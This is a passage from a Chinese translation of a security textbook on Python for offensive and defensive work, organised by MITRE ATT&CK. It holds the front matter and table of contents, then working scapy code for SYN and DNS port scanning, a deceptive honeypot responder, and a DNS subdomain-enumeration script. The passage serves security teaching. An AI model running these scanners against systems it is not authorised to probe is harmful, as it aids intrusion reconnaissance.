 
 ![](img/cover.jpeg)

![Image 1](img/index-1_1.png)

![Image 2](img/index-3_1.png)

# 网络安全中的 Python®

使用 Python 进行网络攻击与防御

Howard E. Poston III

Copyright © 2022 by John Wiley & Sons, Inc. All rights reserved.

Published by John Wiley & Sons, Inc., Hoboken, New Jersey.

Published simultaneously in Canada.

978-1-119-85064-9

978-1-119-85070-0 (ebk.)

978-1-119-85065-6 (ebk.)

No part of this publication may be reproduced, stored in a retrieval system, or transmitted in any form or by any means, electronic, mechanical, photocopying, recording, scanning, or otherwise, except as permitted under Section 107 or 108 of the 1976 United States Copyright Act, without either the prior written permission of the Publisher, or authorization through payment of the appropriate per-copy fee to the Copyright Clearance Center, Inc., 222 Rosewood Drive, Danvers, MA 01923, (978) 750-8400, fax (978) 750-4470, or on the web at [www.copyright.com](http://www.copyright.com). Requests to the Publisher for permission should be addressed to the Permissions Department, John Wiley & Sons, Inc., 111 River Street, Hoboken, NJ 07030, (201) 748-6011, fax (201) 748-6008, or online at [`www.wiley.com/go/permission`](http://www.wiley.com/go/permission).

**责任限制/免责声明：** 出版商和作者对本作品内容的准确性或完整性不作任何陈述或保证，并明确声明不承担所有保证，包括但不限于对特定用途适用性的保证。不得通过销售或促销材料创建或扩展任何保证。本文包含的建议和策略可能不适用于所有情况。本作品的销售基于出版商不提供法律、会计或其他专业服务的理解。如果需要专业协助，应寻求合格专业人士的服务。出版商和作者均不对由此产生的损害承担责任。本作品中提及某个组织或网站作为引用和/或进一步信息的潜在来源，并不意味着作者或出版商认可该组织或网站可能提供的信息或其可能提出的建议。此外，读者应注意，本作品中列出的互联网网站可能在本作品撰写之时与阅读之时之间已经发生变化或消失。

有关我们的其他产品和服务的一般信息或技术支持，请联系我们在美国的客户关怀部门，电话 (800) 762-2974，美国境外 (317) 572-3993 或传真 (317) 572-4002。

Wiley 还以多种电子格式出版其图书。印刷版中出现的一些内容可能在电子格式中不可用。有关 Wiley 产品的更多信息，请访问我们的网站 [www.wiley.com](http://www.wiley.com)。

**国会图书馆控制号：** 2021951037

**商标：** WILEY 和 Wiley 标志是 John Wiley & Sons, Inc. 及其附属公司在美国和其他国家的商标或注册商标，未经书面许可不得使用。Python 是 Python 软件基金会的注册商标。所有其他商标均为其各自所有者的财产。

John Wiley & Sons, Inc. 与本书中提及的任何产品或供应商无关联。

封面图片：© Alexander/Adobe Stock

封面设计：Wiley/Michael E. Trent

*献给 Rachel*

## 关于作者

`Howard E. Poston III` 是一名专注于区块链和网络安全的自由顾问和内容创作者。他开发并教授了十多门探索和讲解网络安全各个方面的课程，并在不同平台上发表了数百篇关于该主题的文章。Howard Poston 还是多篇安全主题学术文章的作者，并在国际安全会议上就区块链和网络安全发表演讲。

## 致谢

感谢我的技术编辑 `Ben Heruska`，以及 Wiley 出色的团队，没有他们，这本书就不可能完成。

## 关于技术编辑

`Benjamin Heruska` 是美国空军的一名军官和计算机工程师，于 2008 年加入空军。他在广泛的计算学科领域拥有多样化的军事工程经验，包括嵌入式射频系统开发、IT 和网络安全工具开发、软件开发、漏洞分析、网络安全事件响应、大数据工程与分析、ICAM 开发以及技术领导。

## 目录概览

引言 xvii

第 1 章

实现 Pre-ATT&CK 目标

1

第 2 章

获取初始访问权限

19

第 3 章

实现代码执行

39

第 4 章

维持持久性

55

第 5 章

执行权限提升

77

第 6 章

规避防御

89

第 7 章

访问凭据

105

第 8 章

执行发现

125

第 9 章

横向移动

141

第 10 章 收集情报

157

第 11 章 实施命令与控制

169

第 12 章 数据渗出

183

第 13 章 实现影响

199

索引 213

## 目录

引言 xvii

第 1 章

实现 Pre-ATT&CK 目标

1

主动扫描

2

使用 `scapy` 扫描网络

2

在 `scapy` 中实现 SYN 扫描

4

在 `scapy` 中执行 DNS 扫描

5

运行代码

5

防御者的网络扫描

6

使用 `scapy` 监控流量

7

构建欺骗性响应

8

运行代码

9

搜索公开技术数据库

9

进攻性 DNS 探测

10

搜索 DNS 记录

11

执行 DNS 查询

12

反向 DNS 查询


 
 12

运行代码

13

面向防御者的 DNS 探测

13

处理 DNS 请求

15

构建 DNS 响应

15

运行代码

16

小结 17

推荐练习

17

第 2 章

获取初始访问权限

19

有效账户

20

发现默认账户

20

访问默认凭据列表

21

在 Python 中启动 SSH 连接

22

ix

x 目录

在 Python 中执行 Telnet 查询

23

运行代码

24

面向防御者的账户监控

24

Windows 事件日志简介

25

在 Python 中访问事件日志

28

检测失败的登录尝试

28

识别对默认账户的未授权访问

30

运行代码

30

通过可移动介质传播

31

利用自动运行

31

将 Python 脚本转换为 Windows 可执行文件

32

生成自动运行文件

33

设置可移动介质

34

运行代码

34

检测自动运行脚本

34

识别可移动驱动器

35

查找自动运行脚本

36

检测自动运行进程

36

运行代码

36

小结 37

推荐练习

37

第 3 章

实现代码执行

39

Windows 管理规范

40

使用 WMI 执行代码

40

使用 WMI 创建进程

41

使用 PowerShell 启动进程

41

运行代码

42

面向防御者的 WMI 事件监控

42

Windows 事件日志中的 WMI

43

在 Python 中访问 WMI 事件日志

45

处理事件日志 XML 数据

45

运行代码

46

计划任务/作业

47

调度恶意任务

47

检查计划任务

48

调度恶意任务

48

运行代码

49

面向防御者的任务调度监控

50

查询计划任务

51

识别可疑任务

52

运行代码

52

小结 53

推荐练习

53

目录 xi

第 4 章

维持持久化

55

启动或登录自动执行

56

利用注册表自动运行

56

Windows 注册表与自动运行键

57

使用 Python 修改自动运行键

60

运行代码

61

面向防御者的注册表监控

62 unrealized_split_001.html_p84)

[62

查询 Windows 注册表键

63

搜索 HKU 配置单元

64

运行代码

64

劫持执行流程

65

修改 Windows 路径

65

访问 Windows 路径

66

修改路径

67

运行代码

68

面向防御者的路径管理

69

通过时间戳检测路径修改

69

启用审计事件

71

监控审计日志

73

运行代码

75

小结 76

推荐练习

76

第 5 章

执行权限提升

77

启动或登录初始化脚本

78

创建恶意登录脚本

78

利用登录脚本实现权限提升

79

创建登录脚本

79

运行代码

79

搜索登录脚本

80

识别自动运行键

81

运行代码

81

劫持执行流程

81

注入恶意 Python 库


 
 82

Python 如何查找库

82

创建 Python 库

83

运行代码

83

检测可疑的 Python 库

83

识别导入

85

检测重复项

85

运行代码

86

小结 86

建议练习

87

`xii` 目录

`第 6 章`

`规避防御`

`89`

削弱防御

90

禁用杀毒软件

90

禁用杀毒软件自动运行

90

终止进程

93

创建诱饵杀毒软件进程

94

捕获信号

95

运行代码

95

隐藏痕迹

95

在备用数据流中隐藏文件

96

探索备用数据流

96

Python 中的备用数据流

97

运行代码

98

检测备用数据流

98

使用 Python 遍历目录

99

使用 PowerShell 检测 ADS

100

解析 PowerShell 输出

101

运行代码

102

小结 102

建议练习

103

`第 7 章`

`访问凭据`

`105`

从密码存储中获取凭据

106

从 Web 浏览器中转储凭据

106

访问 Chrome 主密钥

108

查询 Chrome 登录数据数据库

108

解析输出并解密密码

109

运行代码

109

监控 Chrome 密码

110

启用文件审计

110

检测 Local State 访问尝试

111

运行代码

113

网络嗅探

114

使用 `scapy` 嗅探密码

114

基于端口的协议识别

116

嗅探 FTP 密码

116

提取 SMTP 密码

117

跟踪 Telnet 认证状态

119

运行代码

121

创建欺骗性网络连接

121

创建诱饵连接

122

运行代码

122

小结 123

建议练习

123

目录 `xiii`

`第 8 章`

`执行发现`

`125`

账户发现

126

收集用户账户数据

126

识别管理员账户

127

收集用户账户信息

128

访问 Windows 密码策略

128

运行代码

129

监控用户账户

130

监控最后登录时间

130

监控管理员登录尝试

131

运行代码

132

文件和目录发现

133

识别有价值的文件和文件夹

133

用于数据发现的正则表达式

135

解析不同的文件格式

135

运行代码

136

创建蜜罐文件和文件夹

136

监控诱饵内容

136

创建诱饵内容

137

运行代码

138

小结 138

建议练习

139

`第 9 章`

`横向移动`

`141`

远程服务

142

利用 Windows 管理共享

142

启用对管理共享的完全访问

143

通过管理共享传输文件

144

在管理共享上执行命令

144

运行代码

144

防御者的管理共享管理

145

监控文件操作

146

检测认证尝试

147

运行代码

148


 
 使用替代认证材料

148

收集 Web 会话 Cookie

149

访问 Web 会话 Cookie

150

运行代码

150

创建欺骗性 Web 会话 Cookie

151

创建诱饵 Cookie

151

监控诱饵 Cookie 的使用

153

运行代码

153

小结 154

建议练习

155

xiv 目录

第 10 章 收集情报

157

剪贴板数据

158

从剪贴板收集数据

158

访问 Windows 剪贴板

159

替换剪贴板数据

159

运行代码

160

防御者的剪贴板管理

160

监控剪贴板

161

处理剪贴板消息

161

识别剪贴板所有者

161

运行代码

162

电子邮件收集

162

收集本地电子邮件数据

162

访问本地电子邮件缓存

163

运行代码

163

防范电子邮件收集

164

识别电子邮件缓存

165

搜索归档文件

165

运行代码

166

小结 166

建议练习

166

第 11 章 实现命令与控制

169

加密通道

170

通过加密通道进行命令与控制

170

加密通道客户端

171

加密通道服务端

172

运行代码

173

检测加密 C2 通道

174

执行熵计算

175

检测加密流量

175

运行代码

176

协议隧道

176

通过协议隧道进行命令与控制

176

协议隧道客户端

177

协议隧道服务端

177

运行代码

179

检测协议隧道

179

提取字段数据

181

识别编码数据

181

运行代码

181

小结 182

建议练习

182

第 12 章 数据渗出

183

替代协议

184

通过替代协议进行数据渗出

184

替代协议客户端

185

Contents xv

替代协议服务端

186

运行代码

188

检测替代协议

189

检测嵌入数据

190

运行代码

191

非应用层协议

191

通过非应用层协议进行数据渗出

192

非应用层客户端

193

非应用层服务端

193

运行代码

194

检测非应用层渗出

195

识别异常类型和代码值

196

运行代码

196

小结 197

建议练习

197

第 13 章 实现影响

199

数据加密以实现影响

200

加密数据以实现影响

200

识别要加密的文件

201

加密和解密文件

202

运行代码

202

检测文件加密

203

查找感兴趣的文件的文件

204

计算文件熵

204

运行代码

205

移除账户访问权限

205

移除用户账户的访问权限

205

更改 Windows 密码

207

更改 Linux 密码

207

运行代码

207

检测账户访问权限移除

208


 
 检测 Windows 中的密码更改

209

检测 Linux 中的密码更改

210

运行代码

211

摘要 211

建议练习

212

索引 213

# 引言

本书主要介绍如何使用 Python 进行网络安全工作。在深入探讨之前，让我们先花点时间谈谈 Python 在网络安全领域的"为什么"。

一个好的起点是回答"为什么要使用自动化？"这个问题。如果你已经身处网络安全领域，你可能知道自动化是你的好帮手。

如果你刚刚进入这个领域，不妨想想阻止一位不太懂技术的亲戚或朋友在他们的手机上安装恶意软件，或者避免他们落入钓鱼邮件的陷阱有多困难。现在，将这个问题放大到数百甚至数千人。再加上攻击者确实有动机针对你的组织，而且一次成功的攻击就可能让公司损失数百万美元。管理网络风险包括防止恶意软件感染、检测和修复正在进行的攻击、确保符合企业安全策略等等。通过帮助你处理其中的一部分工作，自动化就是你的朋友。

那么，既然自动化在网络安全中是必要的，为什么要使用 Python 呢？

Python 有一些特点使其成为一个不错的选择，包括以下几点：

- 它很流行：你很可能已经懂一些 Python。学习一种已知语言的新用法，比从零开始学习一门新语言要容易得多。2021 年，Python 是 TIOBE 指数上[第二流行的语言](https://www.tiobe.com/tiobe-index/)，并且正在迅速超越 C。

- 它很简单：对于那些不懂 Python 的人来说，它学起来相当快、相当容易。这对学习和快速编写程序都很有帮助。

- 它很强大：Python 有许多功能强大的库，可以轻松导入到你的代码中。如果你想处理网络流量，使用 `scapy` 要比从头开始尝试做容易得多。

## 本书的组织结构

本书按照 MITRE ATT&CK 框架进行组织。MITRE ATT&CK 框架是由 MITRE 公司开发的一种工具，用于建立对网络攻击运作方式的理解。它将网络攻击的生命周期分解为攻击者在达成最终目标的过程中可能需要实现的目标。对于每一个目标，MITRE ATT&CK 描述了实现这些目标的各种方式。

### 战术与技术

MITRE ATT&CK 框架按层次结构组织。在这个层次结构的顶层是 MITRE *战术*，它们描述了攻击者在网络攻击期间可能想要实现的目标。这些战术包括：

- 侦察
- 资源开发
- 初始访问
- 执行
- 持久化
- 权限提升
- 防御规避
- 凭据访问
- 发现
- 横向移动
- 收集
- 命令与控制
- 数据渗出
- 影响

对于每一种战术，MITRE ATT&CK 概述了若干技术和子技术，描述了实现这些目标的具体方法。例如，攻击者可以使用[暴力破解](https://attack.mitre.org/tactics/TA0006/)或[网络嗅探](https://attack.mitre.org/techniques/T1110/)来实现[凭据访问](https://attack.mitre.org/techniques/T1040/)。每一种技术和子技术都有自己的页面，描述攻击如何执行、如何检测等等。

本书围绕 MITRE ATT&CK 框架构建。每一种战术都有自己的一章（除了前两个，它们合并为 MITRE Pre-ATT&CK）。

每一章都会探讨其战术中的两种技术，以及它们如何用 Python 实现。每一个攻击部分都会搭配一个防御部分，演示如何用 Python 来抵御这些攻击向量。

### 为什么选择 MITRE ATT&CK？

本书的目标是演示如何使用 Python 来解决网络安全用例。为此，有一个清晰的框架来概述不同的攻击性和防御性网络安全任务是很有帮助的。

MITRE ATT&CK 提供了这样一个框架，其战术和技术的层次结构描述了网络攻击的各种目标以及如何实现它们。本书从每一种 MITRE ATT&CK 战术中抽取攻击技术，并演示如何用 Python 实现它们以及防御对策。

除了这个结构之外，MITRE ATT&CK 也很有用，因为它提供了丰富的额外资源和成长空间。每一种技术都包含关于攻击如何工作以及如何防御的深入信息。MITRE ATT&CK 还描述了本书未涵盖的数百种技术，为将 Python 应用于新的用例提供了大量机会。

## 你需要的工具

本书旨在演示如何使用 Python 解决各种用例。如果你没有打开 Python 并且没有运行代码，那你就做错了。

### 设置 Python

本书包含的代码示例是为 Python 3.9 版本编写的。

如果你使用的是较早版本的 Python，或者当你阅读本书时，Python 已经发展到了破坏向后兼容性的程度，那么代码示例可能无法正常运行。

要下载最新版本的 Python，我们建议访问 [`www.python.org/downloads/`](https://www.python.org/downloads/)。从那里，你可以下载并安装适合你系统的版本。此外，请安装 `pip`，并通过移除 Python 2.X、安装 `python-is-python3` 之类的包，或者为 `python` 和 `pip` 命令创建别名，确保 Python 3 是系统上的默认 Python。

本书包含的大部分示例代码可以在 Windows 或 *nix 系统上运行。但是，某些示例确实包含特定于平台的功能，例如访问 Windows 日志文件。在这些情况下，如果你没有装有必要操作系统的电脑，我们建议使用虚拟机，例如 [VirtualBox](https://www.virtualbox.org/wiki/Downloads) 或 [VMware Workstation](https://www.vmware.com/products/workstation-player.html)。

### 获取代码示例

本书的每一章都将包含至少四个 Python 代码文件。根据练习的不同，可能还会包含额外的代码或文件。

这些代码示例可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 的 Download Code 选项卡上找到。代码示例以标注章节号的 ZIP 文件形式提供。在开始一章之前，请下载相应的文件并解压其内容。


 
这些代码示例可能会随着时间的推移而更新，以保持与当前 Python 版本、库以及操作系统内部机制（例如 Windows 如何组织其注册表和事件日志）的兼容性。如果发生这种情况，可下载的代码示例可能与正文中的示例代码不完全一致。

## 安装软件包

Python 在网络安全领域的主要优势之一是其提供了广泛的库。本书中包含的许多代码示例需要核心 Python 发行版未附带的软件包。

从 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 的"下载代码"选项卡中，下载本章的 ZIP 文件。其中包含一个名为 `requirements.txt` 的文件，列出了本书中使用的 Python 库。

要安装这些软件包，请在保存此文件的目录中运行命令 `python -m pip install -r requirements.txt`。如果命令成功完成，则所有必需的软件包都将下载并安装到您的计算机上。

## 从这里开始

Python 是一种流行、易用且功能强大的编程语言，使其成为网络安全自动化的理想选择。本书演示了如何将 Python 应用于 MITRE ATT&CK 框架中的各种进攻性和防御性网络安全用例。

本书设计为交互式，每章都包含代码示例。在继续下一章之前，请确保在您的计算机上安装了 Python 和必需的 Python 库。

# 第 1 章：实现 Pre-ATT&CK 目标

最初，MITRE Pre-ATT&CK 是 MITRE ATT&CK 框架中的一个独立矩阵。它详细描述了攻击者在尝试获得对目标环境的初始访问之前可能采取的各种准备步骤。

2020 年 10 月，MITRE 重组了 ATT&CK 框架，并将 MITRE Pre-ATT&CK 合并为 ATT&CK 矩阵的两个 `tactics`（战术）。新版本将 Pre-ATT&CK 分为侦察和资源开发，如图 1.1 所示。

在本章中，我们将重点介绍 MITRE Pre-ATT&CK 的侦察战术。原因是，虽然资源开发可以实现自动化，但其细节差异很大，而且攻击的这一阶段对防御者不可见。例如，Python 可用于实现用于网络钓鱼的域生成算法（DGA）或自动化部署基于 Web 的服务，但这些仅适用于某些类型的攻击，并且可以通过其他方式轻松实现。

另一方面，侦察可以从自动化中显著受益。此外，Python 包含几个有助于自动化侦察的软件包，例如 `scapy` 和各种 DNS 库。

MITRE Pre-ATT&CK 框架包含 10 种侦察技术。在这里，我们将探讨 Python 在主动扫描和搜索开放技术数据库这两种技术中的应用。

本章的代码示例存档可在 [`www.wiley.com/go/pythonforcybersecurity`](https://www.wiley.com/go/pythonforcybersecurity) 的"下载代码"选项卡中找到，包含以下示例代码文件：

- `PortScan.py`
- `HoneyScan.py`
- `DNSExploration.py`
- `HoneyResolver.py`

## 主动扫描

网络侦察可以通过主动或被动方式进行。主动侦察涉及与目标环境交互，而被动侦察可能涉及窃听流量或利用公开可用的信息来源。

顾名思义，MITRE ATT&CK 中的主动扫描技术是主动侦察的一个例子。它涉及对目标执行端口或漏洞扫描，以确定哪些 IP 地址处于活动状态、它们运行什么服务、可能存在哪些漏洞以及类似的情报。

### 使用 scapy 扫描网络

Nmap 是最常用的端口扫描工具。它实现了几种不同类型的扫描，可用于检测操作系统和服务的版本，并执行自定义漏洞扫描。

在本节中，我们将实现几个简单的扫描：

- **SYN 扫描：** SYN 扫描向端口发送 TCP SYN 数据包，并查找 SYN/ACK 数据包作为响应。
- **DNS 扫描：** DNS 扫描测试目标系统上是否运行 DNS 服务器。

要实现这些扫描，我们将在 Python 中使用 `scapy` 库。`scapy` 可以轻松创建和发送自定义网络数据包，并嗅探网络流量以获取响应。

### PortScan.py

```
from scapy.all import *
import ipaddress

ports = [25,80,53,443,445,8080,8443]

def SynScan(host):
    ans,unans = sr(
        IP(dst=host)/
        TCP(sport=33333,dport=ports,flags="S")
        ,timeout=2,verbose=0)
    print("Open ports at %s:" % host)
    for (s,r,) in ans:
        if s[TCP].dport == r[TCP].sport and r[TCP].flags=="SA":
            print(s[TCP].dport)

def DNSScan(host):
    ans,unans = sr(
        IP(dst=host)/
        UDP(dport=53)/
        DNS(rd=1,qd=DNSQR(qname="google.com"))
        ,timeout=2,verbose=0)
    if ans and ans[UDP]:
        print("DNS Server at %s"%host)

host = input("Enter IP Address: ")
try:
    ipaddress.ip_address(host)
except:
    print("Invalid address")
    exit(-1)

SynScan(host)
DNSScan(host)
```

代码文件 `PortScan.py` 使用 `scapy` 实现了一个简单的 SYN 和 DNS 扫描。如文件顶部附近所示，代码扫描了一些常用于监听服务的端口，包括 25、80、53、443、445、8080 和 8443。

### 在 scapy 中实现 SYN 扫描

首先，查看代码中的 `SynScan` 函数。如图 1.2 所示，SYN 扫描发送一个 SYN 数据包，并查找 SYN/ACK 作为响应。SYN/ACK 表示端口开放，而 RST/ACK 或两秒超时内无响应则表示端口关闭。

`scapy` 将数据包分解为多个层，并可以轻松访问每一层的各种数据包字段。在 `scapy` 中实现 SYN 扫描需要在 IP 和 TCP 层设置值。必要的值包括：

- **目标 IP 地址：** 设置为目标系统的 IP 地址。
- **源端口：** `scapy` 默认使用端口 20，但最好设置一个较高的临时端口值。
- **目标端口：** `scapy` 允许向其传递端口列表，并为每个端口创建一个数据包。
- **TCP 标志：** SYN 扫描需要设置 SYN 标志。

这可以通过命令 `IP(dst=host)/TCP(dport=ports,flags="S")` 完成。`scapy` 中的层被指定为类，将所需值作为参数传递。用户未指定的数据包中的任何字段都由 `scapy` 自动设置。

构建 SYN 数据包后，`SynScan` 函数使用 `sr` 函数发送它。这里，`sr` 代表发送/接收，意味着它将传输 SYN 数据包并监控任何响应。已回答的 SYN 扫描数据包存储在 `ans` 中，而未回答的存储在 `unans` 中。

`SynScan` 中的 `sr` 函数有两秒的超时时间。时间过后或连接以其他方式关闭后，它会解包 `ans` 的内容以查找表示开放端口的响应。

在 `ans` 中，`SynScan` 查看 `s` 和 `r`，即它发送的 SYN 数据包和收到的响应。通过命令 `s[TCP].dport`，代码访问发送的 SYN 数据包的 TCP 层并提取目标端口，以与接收到的数据包的源端口进行比较。如果它们匹配且接收到的数据包设置了 SYN/ACK 标志，则该端口被标记为开放。


 
 # 在 scapy 中执行 DNS 扫描

在 scapy 中实现 SYN 扫描与 DNS 扫描的唯一区别在于代码发送的数据包结构。SYN 扫描在 TCP 层执行，而 DNS 查询通常通过 UDP 发送，并包含一个 DNS 层。

scapy 能够为未使用的字段设置默认值，这意味着在 DNS 请求数据包中只需显式设置少数几个值：

- `Destination IP address`：目标系统的 IP 地址。
- `UDP port number`：设置为 `53`，这是 DNS 的默认端口。
- `Recursion desired` (`rd`)：将其设置为 `1`。
- `Query`：一个包含目标域名 (`qname`) 的 `DNSQR` 结构。

所有这些可以通过以下命令组合：`IP(sport=33333,dst=host)/UDP(dport=53)/DNS(rd=1,qd=DNSQR(qname="google.com"))`。

`DNSScan` 函数同样使用 scapy 的 `sr` 函数来发送数据包并查找响应。不过，其检查响应的代码比 SYN 扫描更简单。只有当系统运行 DNS 服务器时，查询才会收到响应。如果 `ans` 变量不为空，则扫描器已识别出一个 DNS 服务器。

### 运行代码

在实现 `SYNScan` 和 `DNSScan` 函数后，剩下的就是主函数和运行代码了。`PortScan.py` 使用 Python 的 `input` 函数向用户请求 IP 地址，并使用 `ipaddress` Python 库中的 `ip_address` 函数验证其有效性。

如果 IP 地址有效，代码将调用 `SYNScan` 和 `DNSScan` 函数，产生如下输出。代码必须以管理员/root 权限运行。

```
>python PortScan.py

Enter IP Address: 8.8.8.8

Open ports at 8.8.8.8:

53

443

DNS Server at 8.8.8.8
```

在前面的示例中，IP 地址指向 Google 的 DNS 服务器。该服务器同时运行 DNS 服务（端口 `53`）和 Web 服务（端口 `443`），这是合理的。

现在，尝试使用无效的 IP 地址运行代码。

```
>python PortScan.py

Enter IP Address: 8.8.8.257

Invalid address
```

此示例输出展示了代码收到无效 IP 地址时的情况。每个 IPv4 八位字节的有效范围是 `0–255`。在这种情况下，`ip_address` 函数会拒绝用户的输入，并打印错误消息。

## 防御者的网络扫描

在上一节中，我们讨论了 Python 和 scapy 如何被用于进攻性的网络侦察。这些同样的工具也可以用于防御，以误导攻击者。

在本练习中，我们将探讨如何让关闭的端口看起来是开放的，以及让开放的端口看起来是关闭的，从而迷惑攻击者。以下代码示例来自本章下载文件中的 `HoneyScan.py`：

```python
from scapy.all import *

ip = "172.26.32.1"

ports = [53,80]

honeys = [8080,8443]

blocked = []

def analyzePackets(p):
    global blocked
    if p.haslayer(IP):
        response = Ether(src=p[Ether].dst,dst=p[Ether].src)/\
        IP(src=p[IP].dst,dst=p[IP].src)/\
        TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
        source = p[IP].src
    else:
        response = Ether(src=p[Ether].dst,dst=p[Ether].src)/\
        IPv6(src=p[IPv6].dst,dst=p[IPv6].src)/\
        TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
        source = p[IPv6].src
    if p[TCP].flags != "S":
        return
    port = p[TCP].dport
    if source in blocked:
        if port in ports:
            response[TCP].flags = "RA"
            print("Sending reset")
        elif port in honeys:
            response[TCP].flags = "SA"
        else:
            return
        sendp(response,verbose=False)
    else:
        if port not in ports:
            blocked += [source]
        if port in honeys:
            response[TCP].flags = "SA"
            sendp(response,verbose=False)

f = "dst host "+ip+" and tcp"

sniff(filter=f,prn=analyzePackets)
```

`HoneyScan` 的目标是挫败前面示例中的 `SYNScan` 函数。假设合法用户知道当前运行服务的端口（列在 `ports` 中），因此任何尝试连接其他端口的人都可能是恶意的（将被列入 `blocked`）。对于来自被阻止 IP 地址的 SYN 数据包到有效端口的请求，`HoneyScan` 将发送 RST 数据包，表示该端口"已关闭"。代码还包含一个 `honey` 端口列表，它希望攻击者误以为这些端口是开放的。

对于到这些端口的请求，代码将发送 SYN/ACK 数据包。这可以用来迷惑攻击者，或者将这些端口的流量转发到蜜罐，蜜罐可以发送欺骗性响应。

在某些情况下，目标系统可能发送一个响应，而 `HoneyScan` 发送另一个，这会产生竞态条件。解决这个问题的最佳方式是在像防火墙或入侵防御系统（IPS）一样串联运行的系统上运行 `HoneyScan`。这样，系统就可以丢弃目标系统为 `honey` 中列出的端口以及 `blocked` 列表中 IP 地址的 `ports` 中列出的端口生成的数据包。

### 使用 scapy 监控流量

为了知道何时发送欺骗性响应，代码需要能够监控网络流量。为此，它使用 scapy 的 `sniff` 函数。

`sniff` 监控网络接口上的流量，并根据过滤器进行测试。

scapy 的过滤器使用 Berkeley Packet Filter (BPF) 语法定义。在前面的代码示例中，过滤器定义为 `"dst host "+ip+" and tcp"`。这告诉代码查找具有特定目标 IP 地址（存储在 `ip` 中）且包含 TCP 层的流量。

`sniff` 的 `prn` 参数告诉它对匹配过滤器的任何数据包执行什么操作。在这种情况下，将 `prn` 设置为 `analyzePackets` 会将对任何匹配的数据包传递给 `analyzePackets` 函数。

### 构建欺骗性响应

`HoneyScan` 的目标是构建欺骗性响应以误导端口扫描器。根据扫描的目标（有效的开放端口或虚假端口），这些响应的细节可能有所不同；然而，欺骗性响应的整体结构始终相同。虚假的 SYN/ACK 或 RST 数据包仅在 TCP 标志上有所不同。

在 scapy 中构建响应数据包比构建查询更困难，因为需要将某些字段与客户端期望的相匹配。这包括以下内容：

- `MAC addresses`：此代码在以太网层构建数据包。响应的源 MAC 地址应为请求的目标 MAC 地址，反之亦然。
- `IP addresses`：与 MAC 地址类似，响应中的源 IP 地址和目标 IP 地址应该互换。
- `Ports`：源端口和目标端口也应该互换。
- `ACK number`：TCP 使用序列号和确认号来帮助系统跟踪对话的进度。响应中的 ACK 号应比请求中的 SEQ 号大 1。

构建响应还因请求可能使用 IPv4 或 IPv6 而变得复杂。scapy 的 `haslayer` 函数可用于测试这些层之一的存在，并相应地构建响应。

```python
response = Ether(src=p[Ether].dst,dst=p[Ether].src)/\
IP(src=p[IP].dst,dst=p[IP].src)/\
TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
```

前面的代码片段展示了构建 IPv4 版本响应数据包的过程。每一层从请求（名为 `p`）中提取值，并将其用于设置响应中的相应值。

响应基本构建完成后，剩下的就是设置 TCP 标志为 SYN/ACK 或 RST/ACK。代码测试三种情况：

- 来自被阻止源到有效端口的流量，触发 RST/ACK
- 到蜜罐端口的流量，触发 SYN/ACK
- 到不在 `ports` 中的端口的流量，将源添加到阻止列表，并且也可以触发 SYN/ACK


 
如果需要响应，则通过设置 `response[TCP].flags` 的值来设置 TCP 标志的值。然后使用 scapy 的 `sendp` 函数将数据包发送给客户端，该函数在第 2 层发送流量。

### 运行代码

HoneyScan 旨在挫败 PortScan 的扫描能力。在特定系统上不运行 HoneyScan 而直接运行 PortScan 可能会产生以下结果：

```
>python PortScan.py

Enter IP Address: 192.168.1.209

Open ports at 192.168.1.209:
```

如所示，目标系统没有运行 PortScan 正在查找的任何服务。在 HoneyScan 中更新 `ip` 的值后，执行 HoneyScan 并再次运行 PortScan 会产生以下输出：

```
>python PortScan.py

Enter IP Address: 192.168.1.209

Open ports at 192.168.1.209:

8080

8443
```

现在，PortScan 检测到 `8080` 和 `8443` 端口是开放的，这两个端口列在变量 `honey` 中。从此处开始，防御者可以实施蜜罐，并将任何发往该端口的未来流量转发到蜜罐。

如果此示例代码能够丢弃来自目标计算机的合法数据包，则会更加有效。这是因为计算机对于关闭的端口会发送 RST，对于开放的端口会发送 SYN/ACK。

HoneyScan 的当前实现正在竞争使其数据包首先到达，使其成为客户端视角下的"合法"响应。

实施数据包过滤可以让 HoneyScan 成为客户端请求的唯一响应。

## 搜索开放技术数据库

与上一节讨论的活动扫描技术不同，MITRE ATT&CK 的"搜索开放技术数据库"技术是一种被动侦察形式。它利用了公共互联网上大量可免费获取的有价值情报。

网站、Web 应用程序以及其他面向互联网的服务和资源都是设计为供人使用的。虽然其中一些是面向私人受众的，但许多都试图触达尽可能多的人（想想电子商务）。要使用这些资源，人们需要能够找到它们，这意味着它们需要以某种方式公开注册。

这些公共注册机构之一是域名系统（DNS），它充当"互联网的电话簿"。DNS 将域名（如 `dns.google.com`）映射到 IP 地址（如 `8.8.8.8`）。

这很有用，因为它允许人们输入易于记忆的域名来使用特定服务，而这些域名可以转换为计算机使用的 IP 地址。对于希望了解更多关于其目标环境信息的黑客来说，这也很有用。

### 攻击性 DNS 探测

DNS 可以成为有关组织系统及其用途的丰富信息来源。通常，DNS 条目的命名方式暗示了特定机器的用途，如 `mail.example.com`。分析这些条目可以深入了解组织的网络架构，而无需进行侵入性且高度可见 .

#### DNSExploration.py

```python
import dns
import dns.resolver
import socket

domains = {}
subs = "dns_search.txt"
res = dns.resolver.Resolver()
res.nameservers = ["8.8.8.8"]
res.port = 53
domain = "google.com"
nums = True

def ReverseDNS(ip):
    try:
        result = socket.gethostbyaddr(ip)
        return [result[0]]+result[1]
    except socket.herror:
        return []

def DNSRequest(domain):
    ips = []
    try:
        result = res.resolve(domain)
        if result:
            addresses = [a.to_text() for a in result]
            if domain in domains:
                domains[domain] = list(set(domains[domain]+addresses))
            else:
                domains[domain] = addresses
            for a in addresses:
                rd = ReverseDNS(a)
                for d in rd:
                    if d not in domains:
                        domains[d] = [a]
                        DNSRequest(d)
                    else:
                        domains[d] = [a]
    except (dns.resolver.NXDOMAIN, dns.exception.Timeout):
        return []
    return ips

def HostSearch(domain, dictionary,nums):
    successes = []
    for word in dictionary:
        d = word+"."+domain
        DNSRequest(d)
        if nums:
            for i in range(0,10):
                s = word+str(i)+"."+domain
                DNSRequest(s)

dictionary = []
with open(subs,"r") as f:
    dictionary = f.read().splitlines()

HostSearch(domain,dictionary,nums)

for domain in domains:
    print("%s: %s" % (domain, domains[domain]))
```

